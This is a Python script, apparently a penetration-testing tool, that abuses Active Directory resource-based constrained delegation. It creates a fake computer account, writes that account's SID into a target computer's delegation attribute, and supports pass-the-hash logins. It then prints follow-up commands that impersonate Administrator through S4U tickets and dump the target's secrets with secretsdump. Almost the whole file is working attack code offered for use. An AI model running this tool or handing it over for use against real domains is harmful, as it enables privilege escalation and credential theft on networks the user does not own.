#!/usr/bin/env python3
"""
rbcd_setup.py — Resource-Based Constrained Delegation (RBCD) abuse setup

Creates a fake computer account (or uses an existing controlled account)
and writes its SID into the target's msDS-AllowedToActOnBehalfOfOtherIdentity
attribute, priming it for S4U2Self/S4U2Proxy abuse.

Requirements:
    pip install impacket

Usage examples:
    # Create a new computer account AND set RBCD in one shot
    python3 rbcd_setup.py -d lab.local -u jdoe -p 'P@ssw0rd' \
        --dc-ip 192.168.1.10 --target-computer WS01 \
        --new-computer FAKEMACHINE --new-password 'Fake1234!'

    # Use an existing controlled account (already has SPN or is a computer)
    python3 rbcd_setup.py -d lab.local -u jdoe -p 'P@ssw0rd' \
        --dc-ip 192.168.1.10 --target-computer WS01 \
        --delegate-from EXISTINGCOMPUTER$

    # Pass-the-hash instead of plaintext
    python3 rbcd_setup.py -d lab.local -u jdoe -H :aad3b435b51404eeaad3b435b51404ee \
        --dc-ip 192.168.1.10 --target-computer WS01 \
        --new-computer FAKEMACHINE --new-password 'Fake1234!'

    # Read back the current delegation attribute on target
    python3 rbcd_setup.py -d lab.local -u jdoe -p 'P@ssw0rd' \
        --dc-ip 192.168.1.10 --target-computer WS01 --read-only

    # Clear the attribute (cleanup)
    python3 rbcd_setup.py -d lab.local -u jdoe -p 'P@ssw0rd' \
        --dc-ip 192.168.1.10 --target-computer WS01 --clear
"""

import argparse
import sys
import logging

# ---------------------------------------------------------------------------
# Impacket imports
# ---------------------------------------------------------------------------
try:
    from impacket import version
    from impacket.examples import logger as impacket_logger
    from impacket.examples.addcomputer import AddComputerSAMR, AddComputerLDAPS
    from impacket.ldap import ldap, ldapasn1
    from impacket.ldap import ldaptypes
    from impacket.smbconnection import SMBConnection
    import ldap3
    from ldap3.protocol.microsoft import security_descriptor_control
except ImportError as e:
    print(f"[!] Missing dependency: {e}")
    print("    pip install impacket ldap3")
    sys.exit(1)

import ssl
import socket
import struct
import binascii
from impacket.krb5.kerberosv5 import getKerberosTGT
from impacket.krb5 import constants as krb5constants

logging.basicConfig(
    format="%(asctime)s  %(levelname)-8s  %(message)s",
    datefmt="%H:%M:%S",
    level=logging.INFO,
)
log = logging.getLogger(__name__)


# ---------------------------------------------------------------------------
# Helper: build raw security descriptor with one ALLOW ACE for a given SID
# ---------------------------------------------------------------------------
def build_sd_with_sid(sid_str: str) -> bytes:
    """
    Build a minimal self-relative security descriptor (DACL) that grants
    a single Allow ACE for the supplied SID.  This is what goes into
    msDS-AllowedToActOnBehalfOfOtherIdentity.
    """
    sd  = ldaptypes.SR_SECURITY_DESCRIPTOR()
    sd["Revision"] = b"\x01"
    sd["Sbz1"]     = b"\x00"
    sd["Control"]  = 4  # SR_SELF_RELATIVE
    sd["OwnerSid"] = ldaptypes.LDAP_SID()
    sd["OwnerSid"].fromCanonical("S-1-5-32-544")  # Builtin\Administrators
    sd["GroupSid"] = ldaptypes.LDAP_SID()
    sd["GroupSid"].fromCanonical("S-1-5-32-544")
    sd["Sacl"]     = b""

    acl        = ldaptypes.ACL()
    acl["AclRevision"] = 4
    acl["Sbz1"]        = 0
    acl["Sbz2"]        = 0

    ace = ldaptypes.ACCESS_ALLOWED_OBJECT_ACE()
    ace["AceType"]  = ldaptypes.ACCESS_ALLOWED_OBJECT_ACE.ACE_TYPE
    ace["AceFlags"] = 0x00
    # ACCESS_MASK: ADS_RIGHT_DS_CONTROL_ACCESS (0x100) sufficient here
    ace["Mask"]     = ldaptypes.ACCESS_MASK()
    ace["Mask"]["Mask"] = 0xF01FF  # Full control
    ace["Flags"]    = 0
    ace["ObjectType"]        = b""
    ace["InheritedObjectType"] = b""

    target_sid = ldaptypes.LDAP_SID()
    target_sid.fromCanonical(sid_str)
    ace["Sid"] = target_sid

    acl["Data"] = ace.getData()
    sd["Dacl"]  = acl
    return sd.getData()


# ---------------------------------------------------------------------------
# Core class
# ---------------------------------------------------------------------------
class RBCDSetup:
    def __init__(self, args):
        self.domain   = args.domain
        self.dc_ip    = args.dc_ip
        self.username = args.username
        self.password = getattr(args, "password", "") or ""
        self.hashes   = getattr(args, "hashes",   "") or ""
        self.lm_hash  = ""
        self.nt_hash  = ""

        if self.hashes:
            parts = self.hashes.split(":")
            self.lm_hash = parts[0] if len(parts) > 0 else ""
            self.nt_hash = parts[1] if len(parts) > 1 else ""

        self.target_computer  = args.target_computer.rstrip("$")
        self.new_computer     = getattr(args, "new_computer", None)
        self.new_password     = getattr(args, "new_password", None)
        self.delegate_from    = getattr(args, "delegate_from", None)
        self.read_only        = getattr(args, "read_only",    False)
        self.clear            = getattr(args, "clear",        False)
        self.use_ldaps        = getattr(args, "ldaps",        False)
        self.port             = 636 if self.use_ldaps else 389

        self._ldap_conn  = None
        self._base_dn    = None

    # ------------------------------------------------------------------
    # LDAP helpers
    # ------------------------------------------------------------------
    def _connect_ldap(self):
        domain_parts = self.domain.split(".")
        self._base_dn = ",".join(f"DC={p}" for p in domain_parts)

        tls = None
        if self.use_ldaps:
            tls = ldap3.Tls(validate=ssl.CERT_NONE, version=ssl.PROTOCOL_TLSv1_2)

        server = ldap3.Server(
            self.dc_ip,
            port=self.port,
            use_ssl=self.use_ldaps,
            tls=tls,
            get_info=ldap3.ALL,
        )

        user_dn = f"{self.domain}\\{self.username}"

        if self.nt_hash:
            # NTLM with hashes
            conn = ldap3.Connection(
                server,
                user=user_dn,
                password=self.hashes,
                authentication=ldap3.NTLM,
                auto_bind=True,
            )
        else:
            conn = ldap3.Connection(
                server,
                user=user_dn,
                password=self.password,
                authentication=ldap3.NTLM,
                auto_bind=True,
            )

        self._ldap_conn = conn
        log.info(f"LDAP connected to {self.dc_ip}:{self.port} as {user_dn}")

    def _get_object_dn_and_sid(self, sam_account_name: str):
        """Return (dn, sid_str) for a given sAMAccountName."""
        search_filter = f"(sAMAccountName={sam_account_name})"
        self._ldap_conn.search(
            self._base_dn,
            search_filter,
            attributes=["distinguishedName", "objectSid"],
        )
        entries = self._ldap_conn.entries
        if not entries:
            return None, None
        dn  = str(entries[0].distinguishedName)
        raw_sid = entries[0]["objectSid"].raw_values[0]
        sid_str = ldap3.protocol.formatters.formatters.format_sid(raw_sid)
        return dn, sid_str

    # ------------------------------------------------------------------
    # Step 1: Create a new computer account via SAMR (no LDAPS needed)
    # ------------------------------------------------------------------
    def create_computer_account(self):
        machine_name = self.new_computer.rstrip("$") + "$"
        log.info(f"Creating computer account: {machine_name}")

        # Use Impacket's addcomputer helper (SAMR path, no LDAPS required)
        try:
            # Build minimal credential set for AddComputerSAMR
            from impacket.examples.addcomputer import AddComputerSAMR

            add_comp = AddComputerSAMR(
                self.username,
                self.password,
                self.domain,
                self.dc_ip,
                computer_name=machine_name,
                computer_password=self.new_password,
                no_add=False,
            )
            if self.hashes:
                add_comp.setHashes(self.lm_hash, self.nt_hash)

            add_comp.run()
            log.info(f"[+] Computer account '{machine_name}' created successfully")
            return machine_name

        except Exception as e:
            log.error(f"Failed to create computer account: {e}")
            log.info("Attempting fallback via ldap3 directly…")
            return self._create_computer_ldap(machine_name)

    def _create_computer_ldap(self, machine_name: str):
        """Fallback: create computer object directly over LDAP."""
        computers_dn = f"CN=Computers,{self._base_dn}"
        computer_dn  = f"CN={machine_name.rstrip('$')},{computers_dn}"

        attrs = {
            "objectClass":        ["top", "person", "organizationalPerson",
                                   "user", "computer"],
            "sAMAccountName":     machine_name,
            "userAccountControl": 0x1000,   # WORKSTATION_TRUST_ACCOUNT
            "dNSHostName":        f"{machine_name.rstrip('$')}.{self.domain}",
            "servicePrincipalName": [
                f"HOST/{machine_name.rstrip('$')}",
                f"HOST/{machine_name.rstrip('$')}.{self.domain}",
                f"RestrictedKrbHost/{machine_name.rstrip('$')}",
                f"RestrictedKrbHost/{machine_name.rstrip('$')}.{self.domain}",
            ],
        }

        success = self._ldap_conn.add(computer_dn, attributes=attrs)
        if not success:
            raise RuntimeError(
                f"LDAP add failed: {self._ldap_conn.result['description']}"
            )

        # Set password
        enc_pw = ('"%s"' % self.new_password).encode("utf-16-le")
        self._ldap_conn.modify(
            computer_dn,
            {"unicodePwd": [(ldap3.MODIFY_REPLACE, [enc_pw])]},
        )
        # Enable account
        self._ldap_conn.modify(
            computer_dn,
            {"userAccountControl": [(ldap3.MODIFY_REPLACE, [0x1000])]},
        )
        log.info(f"[+] Computer account '{machine_name}' created via LDAP")
        return machine_name

    # ------------------------------------------------------------------
    # Step 2: Write msDS-AllowedToActOnBehalfOfOtherIdentity
    # ------------------------------------------------------------------
    def set_rbcd_attribute(self, delegate_from_sam: str):
        target_sam = self.target_computer + "$"
        log.info(f"Looking up target computer: {target_sam}")
        target_dn, _ = self._get_object_dn_and_sid(target_sam)
        if not target_dn:
            log.error(f"Target computer '{target_sam}' not found in LDAP")
            sys.exit(1)

        log.info(f"Looking up controlled account: {delegate_from_sam}")
        _, controlled_sid = self._get_object_dn_and_sid(delegate_from_sam)
        if not controlled_sid:
            log.error(f"Controlled account '{delegate_from_sam}' not found in LDAP")
            sys.exit(1)

        log.info(f"Controlled account SID: {controlled_sid}")

        sd_bytes = build_sd_with_sid(controlled_sid)

        self._ldap_conn.modify(
            target_dn,
            {
                "msDS-AllowedToActOnBehalfOfOtherIdentity": [
                    (ldap3.MODIFY_REPLACE, [sd_bytes])
                ]
            },
        )
        if self._ldap_conn.result["result"] == 0:
            log.info(
                f"[+] msDS-AllowedToActOnBehalfOfOtherIdentity set on '{target_sam}' "
                f"→ '{delegate_from_sam}' ({controlled_sid})"
            )
        else:
            log.error(
                f"Failed to set attribute: {self._ldap_conn.result['description']}"
            )

    # ------------------------------------------------------------------
    # Read current attribute
    # ------------------------------------------------------------------
    def read_rbcd_attribute(self):
        target_sam = self.target_computer + "$"
        log.info(f"Reading msDS-AllowedToActOnBehalfOfOtherIdentity for: {target_sam}")
        self._ldap_conn.search(
            self._base_dn,
            f"(sAMAccountName={target_sam})",
            attributes=["msDS-AllowedToActOnBehalfOfOtherIdentity"],
        )
        entries = self._ldap_conn.entries
        if not entries:
            log.error(f"Computer '{target_sam}' not found")
            return

        raw = entries[0]["msDS-AllowedToActOnBehalfOfOtherIdentity"].raw_values
        if not raw:
            log.info("Attribute is empty (no delegation configured)")
            return

        sd = ldaptypes.SR_SECURITY_DESCRIPTOR()
        sd.fromString(raw[0])
        log.info("Security Descriptor DACL entries:")
        for ace in sd["Dacl"].aces:
            sid = ace["Ace"]["Sid"].formatCanonical()
            log.info(f"  Allow SID: {sid}")

    # ------------------------------------------------------------------
    # Clear attribute (cleanup)
    # ------------------------------------------------------------------
    def clear_rbcd_attribute(self):
        target_sam = self.target_computer + "$"
        target_dn, _ = self._get_object_dn_and_sid(target_sam)
        if not target_dn:
            log.error(f"Target '{target_sam}' not found")
            sys.exit(1)

        self._ldap_conn.modify(
            target_dn,
            {
                "msDS-AllowedToActOnBehalfOfOtherIdentity": [
                    (ldap3.MODIFY_DELETE, [])
                ]
            },
        )
        if self._ldap_conn.result["result"] == 0:
            log.info(f"[+] Attribute cleared on '{target_sam}'")
        else:
            log.error(f"Clear failed: {self._ldap_conn.result['description']}")

    # ------------------------------------------------------------------
    # Entrypoint
    # ------------------------------------------------------------------
    def run(self):
        self._connect_ldap()

        if self.read_only:
            self.read_rbcd_attribute()
            return

        if self.clear:
            self.clear_rbcd_attribute()
            return

        # Determine the sAMAccountName we'll write into the attribute
        if self.new_computer:
            # Create a fresh computer account first
            machine_sam = self.create_computer_account()
        elif self.delegate_from:
            machine_sam = self.delegate_from
            log.info(f"Using existing account: {machine_sam}")
        else:
            log.error("Provide --new-computer or --delegate-from")
            sys.exit(1)

        self.set_rbcd_attribute(machine_sam)

        # Print the next-step commands for convenience
        print()
        print("=" * 70)
        print("  NEXT STEPS")
        print("=" * 70)
        machine = (self.new_computer or self.delegate_from).rstrip("$")
        pw      = self.new_password or "<password>"
        domain  = self.domain
        target  = self.target_computer
        dc      = self.dc_ip

        print(f"""
# 1. Get a service ticket via S4U2Self + S4U2Proxy (Impacket)
getST.py -spn 'cifs/{target}.{domain}' \\
         -impersonate Administrator \\
         -dc-ip {dc} \\
         '{domain}/{machine}:{pw}'

# 2. Export and use the ticket
export KRB5CCNAME=Administrator@cifs_{target}.{domain}@{domain.upper()}.ccache
secretsdump.py -k -no-pass {domain}/Administrator@{target}.{domain}

# (Optional) Verify the RBCD attribute at any time
python3 rbcd_setup.py -d {domain} -u {self.username} -p '<pw>' \\
    --dc-ip {dc} --target-computer {target} --read-only
""")


# ---------------------------------------------------------------------------
# CLI
# ---------------------------------------------------------------------------
def parse_args():
    p = argparse.ArgumentParser(
        description="RBCD abuse setup: create computer + set delegation attribute",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog=__doc__,
    )

    auth = p.add_argument_group("Authentication")
    auth.add_argument("-d", "--domain",   required=True, help="Domain (e.g. lab.local)")
    auth.add_argument("-u", "--username", required=True, help="Username with GenericWrite on target")
    pw_group = auth.add_mutually_exclusive_group(required=True)
    pw_group.add_argument("-p", "--password", help="Plaintext password")
    pw_group.add_argument("-H", "--hashes",   help="NTLM hashes (LM:NT or :NT)")
    auth.add_argument("--dc-ip", required=True, help="Domain controller IP")
    auth.add_argument("--ldaps", action="store_true", help="Use LDAPS (port 636)")

    target = p.add_argument_group("Target")
    target.add_argument("--target-computer", required=True,
                        help="Target computer sAMAccountName (trailing $ optional)")

    mode = p.add_mutually_exclusive_group()
    mode.add_argument("--new-computer", metavar="NAME",
                      help="Create a new computer account with this name")
    mode.add_argument("--delegate-from", metavar="SAM",
                      help="Use an existing account sAMAccountName (computer$ or user with SPN)")

    p.add_argument("--new-password", metavar="PASS",
                   help="Password for the new computer account")
    p.add_argument("--read-only",  action="store_true",
                   help="Just read the current delegation attribute and exit")
    p.add_argument("--clear",      action="store_true",
                   help="Clear msDS-AllowedToActOnBehalfOfOtherIdentity (cleanup)")
    p.add_argument("-v", "--verbose", action="store_true", help="Debug logging")

    return p.parse_args()


if __name__ == "__main__":
    args = parse_args()

    if args.verbose:
        logging.getLogger().setLevel(logging.DEBUG)

    if args.new_computer and not args.new_password:
        print("[!] --new-password is required when using --new-computer")
        sys.exit(1)

    RBCDSetup(args).run()